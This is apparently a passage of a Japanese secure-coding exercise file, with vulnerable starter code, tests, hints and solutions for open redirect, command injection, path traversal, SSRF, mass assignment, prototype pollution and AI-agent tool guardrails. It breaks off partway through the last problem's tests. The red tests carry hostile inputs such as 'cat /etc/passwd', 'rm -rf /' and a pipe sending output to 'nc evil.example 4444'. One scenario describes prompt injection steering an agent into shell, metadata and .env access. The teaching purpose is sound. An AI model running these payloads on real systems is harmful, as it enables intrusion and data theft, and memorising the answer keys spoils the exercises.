import type { PatchProblem, PatchTest } from "@/data/patchSandboxData";

/**
 * Patch Sandbox の追加 7 問（6〜12 問目）。形式は patchSandboxData.ts と同じ。
 * 既存の 1〜5 問と主題が近いもの（Open Redirect / Path Traversal / Prototype Pollution / Mass Assignment）は、
 * 関数名・入力形式・攻撃パターンを変えた別バリアントにしてある。
 * コード中にバッククォートや ${ を使わない（String.raw で埋め込むため）。
 */
const red = (id: string, label: string, call: string, check: string, note?: string): PatchTest => ({ id, kind: "red", label, call, check, note });
const green = (id: string, label: string, call: string, check: string, note?: string): PatchTest => ({ id, kind: "green", label, call, check, note });

/* -------------------------------- 6. Open Redirect（フォールバック方式） -------------------------------- */

const REDIRECT_FALLBACK: PatchProblem = {
  id: "p6-redirect-fallback",
  no: 6,
  title: "Open Redirect②：redirectUrl を相対パスだけにして、不正ならトップへ",
  cwe: "CWE-601",
  relatedModuleId: "s14",
  fnName: "sanitizeRedirectUrl",
  scenario:
    "決済完了ページが、?redirectUrl=… で指定された場所へ利用者を戻します。いまの実装は「https で始まり、かつ自社ドメインを含まない URL」だけを弾くため、//evil.example や javascript: 、自社ドメイン名を文字列に混ぜた外部 URL がそのまま通ります。安全な値だけを返し、怪しい値はトップ \"/\" に落とす sanitizeRedirectUrl(redirectUrl) に直してください。",
  requirements: [
    "許すのは、/ で始まる同一サイト内の相対パスだけ。クエリ（?…）やハッシュ（#…）付きの正当なパスは、そのまま返す。",
    "外部ドメイン・//evil.example・/\\evil.example・javascript:・空白や制御文字を含む値は、すべて \"/\" を返す。",
    "文字列・空文字・undefined など、どんな入力でも例外を投げず、必ず文字列を返す。",
  ],
  initialCode: `// 戻り先として安全な値を返す。危ないときは "/"（トップ）を返す。
function sanitizeRedirectUrl(redirectUrl) {
  // 「http で始まる外部 URL」だけを弾けば十分、と考えている
  if (redirectUrl.startsWith("http") && !redirectUrl.includes("app.example.test")) return "/";
  return redirectUrl;
}
`,
  tests: [
    red("r1", "//evil.example", String.raw`sanitizeRedirectUrl("//evil.example")`, 'threw || r === "/"', "プロトコル相対 URL。ブラウザは外部ホストとして扱う"),
    red("r2", "/\\evil.example", String.raw`sanitizeRedirectUrl("/\\evil.example")`, 'threw || r === "/"', "バックスラッシュは / として解釈される"),
    red("r3", "javascript:alert(1)", String.raw`sanitizeRedirectUrl("javascript:alert(1)")`, 'threw || r === "/"', "危険なスキーム"),
    red("r4", "https://evil.example/x", String.raw`sanitizeRedirectUrl("https://evil.example/x")`, 'threw || r === "/"', "絶対 URL の外部サイト"),
    red("r5", "https://x.evil.example/?app.example.test", String.raw`sanitizeRedirectUrl("https://x.evil.example/?app.example.test")`, 'threw || r === "/"', "自社ドメイン名を文字列に混ぜた偽装。includes での判定は破られる"),
    red("r6", " //evil.example（先頭に空白）", String.raw`sanitizeRedirectUrl(" //evil.example")`, 'threw || r === "/"', "ブラウザは先頭の空白を無視する"),
    red("r7", "/<TAB>/evil.example", String.raw`sanitizeRedirectUrl("/\t/evil.example")`, 'threw || r === "/"', "タブは URL パーサに取り除かれ //evil.example になる"),
    red("r8", "https:evil.example", String.raw`sanitizeRedirectUrl("https:evil.example")`, 'threw || r === "/"', "スラッシュ無しでも絶対 URL 扱いになる"),
    red("r9", "undefined（文字列でない）", String.raw`sanitizeRedirectUrl(undefined)`, 'threw || r === "/"', "例外で落ちず、安全な値に倒す"),
    green("g1", "/dashboard", String.raw`sanitizeRedirectUrl("/dashboard")`, '!threw && r === "/dashboard"'),
    green("g2", "/settings?tab=1#top", String.raw`sanitizeRedirectUrl("/settings?tab=1#top")`, '!threw && r === "/settings?tab=1#top"'),
    green("g3", "/search?q=a//b（クエリ中の //）", String.raw`sanitizeRedirectUrl("/search?q=a//b")`, '!threw && r === "/search?q=a//b"', "クエリの中の // は問題ない"),
    green("g4", "空文字 → トップ", String.raw`sanitizeRedirectUrl("")`, '!threw && r === "/"'),
  ],
  hints: [
    "弾く条件を数えるのではなく、通してよい条件を 1 つだけ決めます。「/ で始まる」かつ「// で始まらない」ものだけ通す、という許可リストの考え方です。",
    "ブラウザが解釈を変える文字（バックスラッシュ・空白・タブ・改行などの制御文字）が 1 つでも入っていたら、判断を避けて \"/\" を返します。",
    "最初に typeof redirectUrl !== \"string\" を確認し、文字列でなければ \"/\" を返します。例外を投げず、いつでも安全な値に倒すのがポイントです。",
  ],
  solution: `function sanitizeRedirectUrl(redirectUrl) {
  if (typeof redirectUrl !== "string" || redirectUrl === "") return "/";
  // 空白・制御文字・バックスラッシュは、ブラウザの解釈で意味が変わるので拒否
  if (/[\\u0000-\\u001f\\u007f\\s\\\\]/.test(redirectUrl)) return "/";
  // 同一サイトの絶対パス（/ 始まりで、// 始まりでない）だけを許可する
  if (!redirectUrl.startsWith("/") || redirectUrl.startsWith("//")) return "/";
  return redirectUrl;
}
`,
  explanation:
    "リダイレクト先は「禁止するものを探す」のではなく「許すものを 1 つに絞る」のが基本です。ドメイン名を含むか（includes）や、http で始まるかの判定は、https://x.evil.example/?app.example.test のような形で簡単に破られます。許可リスト（自サイト内の絶対パスだけ）に絞り、怪しければ安全な既定値（トップ）に倒す設計にすると、見落としが起きても被害が出ません。",
};

/* -------------------------------- 7. コマンドインジェクション -------------------------------- */

const COMMAND_INJECTION: PatchProblem = {
  id: "p7-command-injection",
  no: 7,
  title: "コマンドインジェクション：ping のホスト名を安全に渡す",
  cwe: "CWE-78",
  relatedModuleId: "s17",
  fnName: "buildPingCommand",
  scenario:
    "運用画面に「ホストの疎通確認（ping）」ボタンがあります。いまの実装は、入力されたホスト名を文字列連結してシェルに渡すため、8.8.8.8; cat /etc/passwd のように、; や && や $(…) を混ぜると、任意のコマンドが実行されます。シェルを通さない「引数の配列」を返し、危険な入力は null にする buildPingCommand(host) に直してください。",
  requirements: [
    "安全なホスト名・IP のときだけ、[\"ping\", \"-c\", \"1\", host] の配列を返す（シェルを介さず、引数として渡すため）。",
    "; & | $ ( ) バッククォート 空白 改行 などのシェルのメタ文字を含む入力は、すべて null。",
    "-f や -c 100 のように、ping のオプションとして解釈される「- で始まる入力」も null。",
  ],
  initialCode: `// ping に渡すコマンドを組み立てる。実行は呼び出し側が行う。
function buildPingCommand(host) {
  // ホスト名をそのまま文字列でつなげて、シェルに渡す想定
  return "ping -c 1 " + host;
}
`,
  tests: [
    red("r1", "8.8.8.8; cat /etc/passwd", String.raw`buildPingCommand("8.8.8.8; cat /etc/passwd")`, "threw || r === null", "; で別のコマンドを続ける"),
    red("r2", "a.com && rm -rf /", String.raw`buildPingCommand("a.com && rm -rf /")`, "threw || r === null", "&& で、成功したら次を実行"),
    red("r3", "$(whoami).evil.example", String.raw`buildPingCommand("$(whoami).evil.example")`, "threw || r === null", "コマンド置換"),
    red("r4", "a.com | nc evil.example 4444", String.raw`buildPingCommand("a.com | nc evil.example 4444")`, "threw || r === null", "パイプで外部へ送る"),
    red("r5", "バッククォートによるコマンド置換", String.raw`buildPingCommand("\x60id\x60.example.com")`, "threw || r === null", "旧式のコマンド置換"),
    red("r6", "a.com<LF>id（改行）", String.raw`buildPingCommand("a.com\nid")`, "threw || r === null", "改行は次のコマンドの区切りになる"),
    red("r7", "-f（オプションとして解釈される）", String.raw`buildPingCommand("-f")`, "threw || r === null", "引数をオプションとして解釈させる（引数インジェクション）"),
    red("r8", "-c 100 example.com", String.raw`buildPingCommand("-c 100 example.com")`, "threw || r === null", "空白で引数を増やす"),
    red("r9", "空文字", String.raw`buildPingCommand("")`, "threw || r === null", "空は不正"),
    green("g1", "example.com", String.raw`buildPingCommand("example.com")`, '!threw && JSON.stringify(r) === JSON.stringify(["ping","-c","1","example.com"])'),
    green("g2", "192.168.0.1", String.raw`buildPingCommand("192.168.0.1")`, '!threw && JSON.stringify(r) === JSON.stringify(["ping","-c","1","192.168.0.1"])'),
    green("g3", "sub-domain.example.co.jp", String.raw`buildPingCommand("sub-domain.example.co.jp")`, '!threw && JSON.stringify(r) === JSON.stringify(["ping","-c","1","sub-domain.example.co.jp"])', "ハイフンを含む正当なホスト名"),
  ],
  hints: [
    "シェルの文字列を組み立てると、どんなに文字を除去しても抜け道が残ります。実行は「プログラム名 + 引数の配列」で渡す形（execFile / spawn）にします。",
    "ホスト名として使ってよい文字を、許可リストで決めます。英数字・ドット・ハイフンだけ、という正規表現で全体を検査します。",
    "先頭が英数字であることも条件にします。そうすると - で始まる入力（オプション）が自然に拒否されます。長さの上限（253 文字）も付けましょう。",
  ],
  solution: `function buildPingCommand(host) {
  if (typeof host !== "string" || host.length === 0 || host.length > 253) return null;
  // 英数字・ドット・ハイフンだけ。先頭と末尾は英数字（- 始まりのオプションを防ぐ）
  if (!/^[A-Za-z0-9]([A-Za-z0-9.-]*[A-Za-z0-9])?$/.test(host)) return null;
  // シェルを通さず、プログラム名と引数を分けて渡す（呼び出し側は execFile で実行）
  return ["ping", "-c", "1", host];
}
`,
  explanation:
    "OS コマンドインジェクションの根本対策は「シェルを使わない」ことです。文字列連結でコマンドを作らず、execFile / spawn のように、プログラムと引数を分けて渡す API を使います。そのうえで、入力は許可リスト（英数字・ドット・ハイフン）で検査し、- で始まる値を拒否して引数インジェクションも防ぎます。メタ文字を 1 つずつ取り除くブロックリスト方式は、見落としが必ず出るので使いません。",
};

/* -------------------------------- 8. パストラバーサル（公開ファイル名） -------------------------------- */

const PUBLIC_FILE: PatchProblem = {
  id: "p8-public-file-path",
  no: 8,
  title: "パストラバーサル②：公開ファイル名の正規化と境界判定",
  cwe: "CWE-22",
  relatedModuleId: "s17",
  fnName: "getPublicFilePath",
  scenario:
    "画像・資料の配信 API が、URL の name を公開ディレクトリ /srv/app/public に連結して返します。../ を 1 回取り除くだけの実装は、%2e%2e%2f や二重エンコード、バックスラッシュで破られ、.env のような隠しファイルも配信できてしまいます。安全なパスだけを返す getPublicFilePath(name) に直してください。",
  requirements: [
    "戻り値は、/srv/app/public/ 配下の正規化済みのフルパス。危険なら null。",
    "URL エンコード（%2e%2e%2f）・二重エンコード（%252e）・バックスラッシュ・NUL・先頭 / の絶対パスで、公開ディレクトリの外へ出られないこと。",
    "隠しファイル（.env など、. で始まる名前）と、許可する拡張子（png / jpg / pdf / txt）以外のファイルは、null。img/a/../b.png のような配下に収まる正当なパスは、畳み込んで返す。",
  ],
  setup:
    'const __inb=(r)=>typeof r==="string"&&r.indexOf("/srv/app/public/")===0&&r.split("/").every((s)=>s!==".."&&s.charAt(0)!==".")&&r.indexOf("%")<0&&r.indexOf("\\\\")<0&&r.indexOf("\\0")<0;',
  initialCode: `// 公開ディレクトリ配下のフルパスを返す。外に出る・隠しファイルなら null。
function getPublicFilePath(name) {
  const BASE = "/srv/app/public";
  // 「../」を 1 回取り除けば安全、と考えている
  return BASE + "/" + name.replace("../", "");
}
`,
  tests: [
    red("r1", "../../etc/passwd", String.raw`getPublicFilePath("../../etc/passwd")`, "threw || r === null || __inb(r)", "基本の親ディレクトリ参照"),
    red("r2", "..%2f..%2fetc%2fpasswd", String.raw`getPublicFilePath("..%2f..%2fetc%2fpasswd")`, "threw || r === null || __inb(r)", "スラッシュまでエンコードした形"),
    red("r3", ".env（隠しファイル）", String.raw`getPublicFilePath(".env")`, "threw || r === null || __inb(r)", "公開ディレクトリ内でも、隠しファイルは配信しない"),
    red("r4", "%252e%252e/secret.txt", String.raw`getPublicFilePath("%252e%252e/secret.txt")`, "threw || r === null || __inb(r)", "二重エンコード。1 回デコードしても % が残る"),
    red("r5", "..\\..\\boot.txt", String.raw`getPublicFilePath("..\\..\\boot.txt")`, "threw || r === null || __inb(r)", "バックスラッシュ区切り"),
    red("r6", "/etc/passwd（絶対パス）", String.raw`getPublicFilePath("/etc/passwd")`, "threw || r === null || __inb(r)", "先頭 / は基準を上書きする"),
    red("r7", "docs/../../secret.txt", String.raw`getPublicFilePath("docs/../../secret.txt")`, "threw || r === null || __inb(r)", "途中の .. で外へ出る"),
    red("r8", "a.png%00.txt（NUL バイト）", String.raw`getPublicFilePath("a.png%00.txt")`, "threw || r === null || __inb(r)", "デコード後の NUL"),
    red("r9", "config.json（許可外の拡張子）", String.raw`getPublicFilePath("config.json")`, "threw || r === null", "許可リスト外の拡張子は配信しない"),
    green("g1", "logo.png", String.raw`getPublicFilePath("logo.png")`, '!threw && r === "/srv/app/public/logo.png"'),
    green("g2", "docs/guide.pdf", String.raw`getPublicFilePath("docs/guide.pdf")`, '!threw && r === "/srv/app/public/docs/guide.pdf"'),
    green("g3", "img/a/../b.png", String.raw`getPublicFilePath("img/a/../b.png")`, '!threw && r === "/srv/app/public/img/b.png"', "配下に収まる .. は畳み込む"),
    green("g4", "notes.txt", String.raw`getPublicFilePath("notes.txt")`, '!threw && r === "/srv/app/public/notes.txt"'),
  ],
  hints: [
    "先に 1 回だけデコード（decodeURIComponent）します。デコードした後に % が残っていたら、二重エンコードなので拒否します。",
    "/ で分割して、1 つずつ処理します。\"\" と \".\" は飛ばし、\"..\" は 1 つ戻る（戻る先がなければ null）。先頭が . のセグメント（隠しファイル）は null。",
    "最後に、末尾のファイル名の拡張子が許可リスト（png / jpg / pdf / txt）かを確認し、BASE + \"/\" + 組み立てた配列 を返します。",
  ],
  solution: `function getPublicFilePath(name) {
  const BASE = "/srv/app/public";
  if (typeof name !== "string" || name === "" || name.length > 200) return null;
  let decoded;
  try {
    decoded = decodeURIComponent(name); // デコードは 1 回だけ
  } catch {
    return null;
  }
  // デコード後に % が残る（二重エンコード）・制御文字・バックスラッシュ・絶対パスは拒否
  if (decoded.indexOf("%") >= 0 || /[\\u0000-\\u001f\\\\]/.test(decoded) || decoded.startsWith("/")) return null;
  const out = [];
  for (const seg of decoded.split("/")) {
    if (seg === "" || seg === ".") continue;
    if (seg === "..") {
      if (out.length === 0) return null; // 公開ディレクトリの外へ出る
      out.pop();
      continue;
    }
    if (seg.startsWith(".")) return null; // 隠しファイル
    out.push(seg);
  }
  if (out.length === 0) return null;
  if (!/\\.(png|jpg|pdf|txt)$/i.test(out[out.length - 1])) return null;
  return BASE + "/" + out.join("/");
}
`,
  explanation:
    "パストラバーサルは「正規化してから、境界の内側かを判定する」が鉄則です。デコードは 1 回だけ行い、2 回目以降を許さない（% が残れば拒否）。.. を畳み込む途中で、基準より上に出たら拒否します。さらに、隠しファイルや許可拡張子の外を弾くと、公開ディレクトリに置いてはいけないファイルが紛れていても被害が広がりません。実運用では、ファイル名ではなく ID で引く設計にするのが最も堅実です。",
};

/* -------------------------------- 9. SSRF URL バリデーション -------------------------------- */

const SSRF_URL: PatchProblem = {
  id: "p9-ssrf-url",
  no: 9,
  title: "SSRF：取得してよい URL を許可ホストだけに絞る",
  cwe: "CWE-918",
  relatedModuleId: "s18",
  fnName: "isAllowedFetchUrl",
  scenario:
    "画像のインポート機能が、利用者に指定された URL をサーバーから取得します。いまの実装は、文字列に localhost と 127.0.0.1 が含まれるかを探すだけなので、169.254.169.254（クラウドのメタデータ）・10 進数の IP・IPv6・@ を使った偽装で内部にアクセスされます。取得してよい URL かを判定する isAllowedFetchUrl(urlStr) に直してください。",
  requirements: [
    "許可するのは、http / https で、ホストが images.example.com か api.partner.example のどちらかである URL だけ（true）。それ以外は false。",
    "127.0.0.1・localhost・169.254.169.254・10.0.0.5・[::1]・2130706433・0x7f.0.0.1・file:// など、内部やローカルを指す形は、すべて false。",
    "images.example.com.evil.example や http://images.example.com@127.0.0.1/ のような、許可ホスト名を装った URL、許可ホストでも 80 / 443 以外のポート指定も false。",
  ],
  initialCode: `// サーバーから取得してよい URL なら true。
function isAllowedFetchUrl(urlStr) {
  // 内部アドレスの文字列が含まれていなければよい、と考えている
  if (urlStr.includes("localhost") || urlStr.includes("127.0.0.1")) return false;
  return urlStr.startsWith("http");
}
`,
  tests: [
    red("r1", "http://127.0.0.1/admin", String.raw`isAllowedFetchUrl("http://127.0.0.1/admin")`, "threw || r === false", "ループバック"),
    red("r2", "http://169.254.169.254/latest/meta-data/", String.raw`isAllowedFetchUrl("http://169.254.169.254/latest/meta-data/")`, "threw || r === false", "クラウドのメタデータサービス"),
    red("r3", "http://localhost:8080", String.raw`isAllowedFetchUrl("http://localhost:8080")`, "threw || r === false", "localhost"),
    red("r4", "file:///etc/passwd", String.raw`isAllowedFetchUrl("file:///etc/passwd")`, "threw || r === false", "http 以外のスキーム"),
    red("r5", "http://[::1]/", String.raw`isAllowedFetchUrl("http://[::1]/")`, "threw || r === false", "IPv6 のループバック"),
    red("r6", "http://2130706433/", String.raw`isAllowedFetchUrl("http://2130706433/")`, "threw || r === false", "127.0.0.1 を 10 進数にした形"),
    red("r7", "http://0x7f.0.0.1/", String.raw`isAllowedFetchUrl("http://0x7f.0.0.1/")`, "threw || r === false", "16 進数を混ぜた形"),
    red("r8", "https://images.example.com.evil.example/", String.raw`isAllowedFetchUrl("https://images.example.com.evil.example/")`, "threw || r === false", "許可ホストの名前を先頭に付けた別ドメイン"),
    red("r9", "http://images.example.com@127.0.0.1/", String.raw`isAllowedFetchUrl("http://images.example.com@127.0.0.1/")`, "threw || r === false", "@ より前は認証情報。実際の接続先は 127.0.0.1"),
    red("r10", "http://10.0.0.5/", String.raw`isAllowedFetchUrl("http://10.0.0.5/")`, "threw || r === false", "プライベート IP"),
    red("r11", "https://images.example.com:8080/", String.raw`isAllowedFetchUrl("https://images.example.com:8080/")`, "threw || r === false", "想定外のポート"),
    green("g1", "https://images.example.com/a.png", String.raw`isAllowedFetchUrl("https://images.example.com/a.png")`, "!threw && r === true"),
    green("g2", "http://api.partner.example/v1/items?id=3", String.raw`isAllowedFetchUrl("http://api.partner.example/v1/items?id=3")`, "!threw && r === true"),
    green("g3", "https://images.example.com:443/x.jpg", String.raw`isAllowedFetchUrl("https://images.example.com:443/x.jpg")`, "!threw && r === true"),
  ],
  hints: [
    "文字列に特定の語が含まれるかで判断するのをやめます。new URL(urlStr) で解析し、解析された値（protocol・hostname・port）で判断します。",
    "protocol が http: か https: か、hostname が許可リスト（images.example.com / api.partner.example）に完全一致するかを確認します。hostname は、10 進数や 16 進数の IP も正規化された形で得られます。",
    "u.username / u.password が付いている URL（@ を使った偽装）と、80 / 443 以外のポートも拒否します。解析に失敗したら false です。",
  ],
  solution: `function isAllowedFetchUrl(urlStr) {
  if (typeof urlStr !== "string" || urlStr.length > 2048) return false;
  let u;
  try {
    u = new URL(urlStr); // 文字列ではなく、解析した結果で判断する
  } catch {
    return false;
  }
  if (u.protocol !== "https:" && u.protocol !== "http:") return false;
  if (u.username || u.password) return false;
  if (u.port && u.port !== "80" && u.port !== "443") return false;
  const ALLOWED_HOSTS = ["images.example.com", "api.partner.example"];
  return ALLOWED_HOSTS.includes(u.hostname);
}
`,
  explanation:
    "SSRF 対策は、取得先を許可リストで絞ることが中心です。「内部アドレスを禁止する」ブロックリストは、10 進数・16 進数・IPv6・@ による偽装・DNS リバインディングなど、表記の揺れで必ず破られます。URL を解析して、スキーム・ホスト・ポートで完全一致を確認し、リダイレクトの追従を止め、名前解決後の IP がプライベート帯でないことも確認する、という多層防御が実務の定番です。",
};

/* -------------------------------- 10. Mass Assignment（許可リスト抽出） -------------------------------- */

const PICK_FIELDS: PatchProblem = {
  id: "p10-mass-assignment-pick",
  no: 10,
  title: "Mass Assignment②：更新してよい項目だけを取り出す",
  cwe: "CWE-915",
  relatedModuleId: "s15",
  fnName: "pickUpdatableFields",
  scenario:
    "プロフィール更新 API が、リクエストの JSON から更新用のオブジェクトを作ります。いまの実装は、すべての項目をそのままコピーするため、role や isAdmin、plan を混ぜるだけで権限を書き換えられ、JSON に __proto__ を含めると、プロトタイプまで差し替えられます。更新してよい name と bio だけを取り出す pickUpdatableFields(input) に直してください。",
  requirements: [
    "戻り値は、name と bio（どちらも文字列のものだけ）を含む新しいオブジェクト。それ以外の項目（role・isAdmin・plan・__proto__・constructor など）は、含めない。",
    "JSON.parse で作られた「自分自身のキー __proto__」を渡されても、戻り値や Object.prototype に影響しない。",
    "文字列でない name（数値など）は捨てる。入力が null や配列のときは、空のオブジェクトを返す。",
  ],
  setup:
    'const __ok=(r)=>r!==null&&typeof r==="object"&&Object.keys(r).every((k)=>k==="name"||k==="bio")&&r.isAdmin===undefined&&r.role===undefined&&r.plan===undefined&&({}).isAdmin===undefined;',
  initialCode: `// リクエストの JSON から、更新に使う項目だけを取り出す。
function pickUpdatableFields(input) {
  const out = {};
  // 送られてきた項目を、すべてそのままコピーしている
  for (const key in input) out[key] = input[key];
  return out;
}
`,
  tests: [
    red("r1", '{"name":"A","role":"admin"}', String.raw`pickUpdatableFields({name:"A",role:"admin"})`, "threw || __ok(r)", "権限の項目を混ぜる"),
    red("r2", '{"isAdmin":true}', String.raw`pickUpdatableFields({isAdmin:true,bio:"x"})`, "threw || __ok(r)", "画面にない項目を足す"),
    red("r3", '{"plan":"enterprise"}', String.raw`pickUpdatableFields({plan:"enterprise",name:"A"})`, "threw || __ok(r)", "課金プランの書き換え"),
    red("r4", '__proto__ 経由で isAdmin を継承させる', String.raw`pickUpdatableFields(JSON.parse('{"__proto__":{"isAdmin":true},"name":"x"}'))`, "threw || __ok(r)", "JSON.parse は __proto__ を自分のキーとして作る。代入するとプロトタイプが差し替わる"),
    red("r5", "constructor.prototype 経由", String.raw`pickUpdatableFields(JSON.parse('{"constructor":{"prototype":{"isAdmin":true}},"bio":"x"}'))`, "threw || __ok(r)", "別の経路での汚染の試み"),
    red("r6", "null を渡す", String.raw`pickUpdatableFields(null)`, "threw || __ok(r)", "例外にせず、空にする"),
    green("g1", "name と bio", String.raw`pickUpdatableFields({name:"Alice",bio:"hi"})`, '!threw && JSON.stringify(r) === JSON.stringify({name:"Alice",bio:"hi"})'),
    green("g2", "bio だけ", String.raw`pickUpdatableFields({bio:"only bio"})`, '!threw && JSON.stringify(r) === JSON.stringify({bio:"only bio"})'),
    green("g3", "空のオブジェクト", String.raw`pickUpdatableFields({})`, "!threw && JSON.stringify(r) === \"{}\""),
    green("g4", "文字列でない name は捨てる", String.raw`pickUpdatableFields({name:123,bio:"x"})`, '!threw && JSON.stringify(r) === JSON.stringify({bio:"x"})'),
  ],
  hints: [
    "for…in で全部コピーするのをやめます。「何を受け取るか」を、先に配列で決めておきます。例：const ALLOWED = [\"name\", \"bio\"];",
    "ALLOWED の各項目について、入力に「自分自身のキー」として存在するか（Object.prototype.hasOwnProperty.call）を確認します。継承された値は拾いません。",
    "値が文字列のときだけ、新しいオブジェクトに代入します。入力が null や配列のときは、先に空のオブジェクトを返します。",
  ],
  solution: `function pickUpdatableFields(input) {
  const out = {};
  if (typeof input !== "object" || input === null || Array.isArray(input)) return out;
  // 更新してよい項目を、サーバー側で明示的に列挙する（許可リスト）
  const ALLOWED = ["name", "bio"];
  for (const key of ALLOWED) {
    if (Object.prototype.hasOwnProperty.call(input, key) && typeof input[key] === "string") {
      out[key] = input[key].slice(0, 200);
    }
  }
  return out;
}
`,
  explanation:
    "Mass Assignment は、入力をそのままモデルへ代入すると起きます。対策は、受け取る項目を許可リストで列挙し、そこだけを新しいオブジェクトへコピーすることです。ブロックリスト（role を除く）は、isAdmin のような新しい項目で破られます。hasOwnProperty を使うと、JSON の __proto__ や継承された値を拾いません。権限やプランの変更は、プロフィール更新とは別の API・別の権限で行います。",
};

/* -------------------------------- 11. Prototype Pollution（パス指定の代入） -------------------------------- */

const SET_BY_PATH: PatchProblem = {
  id: "p11-set-by-path",
  no: 11,
  title: "Prototype Pollution②：パス指定の代入（set）を安全にする",
  cwe: "CWE-1321",
  relatedModuleId: "s17",
  fnName: "setByPath",
  scenario:
    "設定画面から「a.b.c に値を入れる」操作を受け付ける setByPath(obj, path, value) があります。path に __proto__.isAdmin や constructor.prototype.x を渡されると、Object.prototype が書き換わり、アプリ内のすべてのオブジェクトに値が生えます（lodash の set で実際に起きた脆弱性と同じ形です）。a.b.c のような正当なパス指定は保ったまま、汚染を防いでください。",
  requirements: [
    "path のどこかに __proto__ / constructor / prototype（完全一致）があれば、何も書き込まず、obj をそのまま返す（または例外を投げる）。",
    "a.b.c のような正当なパスは、途中のオブジェクトを自分のキーとして作りながら、値を書き込み、obj を返す。",
    "constructorName や protoType のような、似た名前の正当なキーは、書き込めること。",
  ],
  setup:
    'function __sp(init,path,val,probe){const t=JSON.parse(init);let r,threw=false;try{r=setByPath(t,path,val);}catch(e){threw=true;}const leaked=Object.prototype[probe]!==undefined||({})[probe]!==undefined;return {r:r,threw:threw,leaked:leaked};}',
  initialCode: `// obj の path（"a.b.c" 形式）に value を書き込む。
function setByPath(obj, path, value) {
  const keys = path.split(".");
  let cur = obj;
  for (let i = 0; i < keys.length - 1; i++) {
    if (typeof cur[keys[i]] !== "object" || cur[keys[i]] === null) cur[keys[i]] = {};
    cur = cur[keys[i]];
  }
  cur[keys[keys.length - 1]] = value;
  return obj;
}
`,
  tests: [
    red("r1", "__proto__.pp11a", String.raw`__sp('{}', "__proto__.pp11a", true, "pp11a")`, "!r.leaked", "最も基本の汚染"),
    red("r2", "constructor.prototype.pp11b", String.raw`__sp('{}', "constructor.prototype.pp11b", "yes", "pp11b")`, "!r.leaked", "__proto__ を使わず constructor 経由で到達する"),
    red("r3", "a.__proto__.pp11c（途中に __proto__）", String.raw`__sp('{"a":{}}', "a.__proto__.pp11c", 1, "pp11c")`, "!r.leaked", "途中の階層からプロトタイプへ"),
    red("r4", "__proto__.isAdmin（権限の汚染）", String.raw`__sp('{"user":{"name":"a"}}', "__proto__.isAdmin", true, "isAdmin")`, "!r.leaked", "認可フラグの汚染。実害が大きい"),
    red("r5", "a.b.constructor.prototype.pp11e", String.raw`__sp('{"a":{"b":{}}}', "a.b.constructor.prototype.pp11e", 1, "pp11e")`, "!r.leaked", "深い階層からの constructor.prototype"),
    red("r6", "prototype.pp11f", String.raw`__sp('{}', "prototype.pp11f", 1, "pp11f")`, "!r.leaked", "prototype キーも許可しない"),
    green("g1", "a.b.c に 1", String.raw`__sp('{}', "a.b.c", 1, "zz")`, '!r.threw && __eq(r.r, {a:{b:{c:1}}})', "途中のオブジェクトを作りながら代入"),
    green("g2", "既存の兄弟キーを保つ", String.raw`__sp('{"a":{"x":1}}', "a.y", 2, "zz")`, '!r.threw && __eq(r.r, {a:{x:1,y:2}})'),
    green("g3", "既存の値を上書き", String.raw`__sp('{"lang":"en"}', "lang", "ja", "zz")`, '!r.threw && __eq(r.r, {lang:"ja"})'),
    green("g4", "constructorName / protoType は正当なキー", String.raw`__sp('{}', "constructorName.protoType", "v", "zz")`, '!r.threw && r.r && r.r.constructorName && r.r.constructorName.protoType === "v"', "部分一致で拒否すると壊れる"),
  ],
  hints: [
    "path.split(\".\") で得たキーのどこかが __proto__ / constructor / prototype なら、代入を始める前に、obj をそのまま返します。完全一致で比べます。",
    "途中のキーをたどるとき、cur[k] が「自分自身のキー」か（hasOwnProperty）を確認します。継承されたもの（Object.prototype など）はたどらず、新しい {} に置き換えます。",
    "空のキー（\"a..b\" のような path）も不正です。typeof path と obj の型も、最初に確認しましょう。",
  ],
  solution: `const BLOCKED = ["__proto__", "constructor", "prototype"];

function setByPath(obj, path, value) {
  if (typeof path !== "string" || path === "" || obj === null || typeof obj !== "object") return obj;
  const keys = path.split(".");
  // 危険なキーや空のキーが 1 つでもあれば、何も書かない
  if (keys.some((k) => k === "" || BLOCKED.includes(k))) return obj;
  let cur = obj;
  for (let i = 0; i < keys.length - 1; i++) {
    const k = keys[i];
    // 自分自身のキーだけをたどる（継承されたプロトタイプはたどらない）
    if (!Object.prototype.hasOwnProperty.call(cur, k) || typeof cur[k] !== "object" || cur[k] === null) cur[k] = {};
    cur = cur[k];
  }
  cur[keys[keys.length - 1]] = value;
  return obj;
}
`,
  explanation:
    "パス指定の代入（set / setWith / merge）は、プロトタイプ汚染の古典的な入口です。対策は、(1) __proto__ / constructor / prototype を完全一致で拒否する、(2) hasOwnProperty で自分のキーだけをたどる、(3) 設定の入れ物に Object.create(null) や Map を使う、の三層です。パスをユーザー入力から受け取る処理は、ライブラリのバージョンを最新に保ち、依存関係の監査で既知の汚染を検出します。",
};

/* -------------------------------- 12. AI ツール実行ガードレール -------------------------------- */

const AI_GUARDRAIL: PatchProblem = {
  id: "p12-ai-tool-guardrail",
  no: 12,
  title: "AI エージェント：ツール実行前のガードレールを書く",
  cwe: "CWE-285",
  relatedModuleId: "s23",
  fnName: "validateToolCall",
  scenario:
    "社内 AI エージェントは、LLM が出力した「ツール呼び出し」を、そのまま実行します。プロンプトインジェクションで LLM が操られると、未許可のツール（run_shell）、内部 URL への取得（169.254.169.254）、機密ファイル（.env）の読み出しなどが実行されてしまいます。実行する前に呼び出しを検査する validateToolCall(call) を作ってください。call は { tool: \"名前\", args: { … } } の形で、戻り値は { allowed: true } か { allowed: false, reason: \"…\" } です。",
  requirements: [
    "許可するツールは、search_docs(query) / get_weather(city) / summarize_text(text) / fetch_page(url) / read_file(path) の 5 つだけ。未知のツール（constructor など継承された名前も含む）は拒否。",
    "引数は、ツールごとに決まった名前・文字列型だけを許可し、余計な引数や、文字列でない値は拒否する。rm -rf や DROP TABLE のような危険なコマンドを含む値も拒否。",
    "fetch_page は https かつ docs.example.com / en.wikipedia.org のみ。read_file は /workspace/docs/ 配下で、.. を含まないパスのみ。",
  ],
  initialCode: `// LLM が出したツール呼び出しを、実行してよいか判定する。
function validateToolCall(call) {
  // ツール名が文字列なら、だいたい大丈夫だろうと考えている
  if (call && typeof call.tool === "string") return { allowed: true };
  return { allowed: false, reason: "invalid call" };
}
`,
  tests: [
    red("r1", "未許可のツール run_shell", String.raw`validateToolCall({tool:"run_shell",args:{cmd:"rm -rf /"}})`, "threw || (r && r.allowed === false)", "許可リストにないツール"),
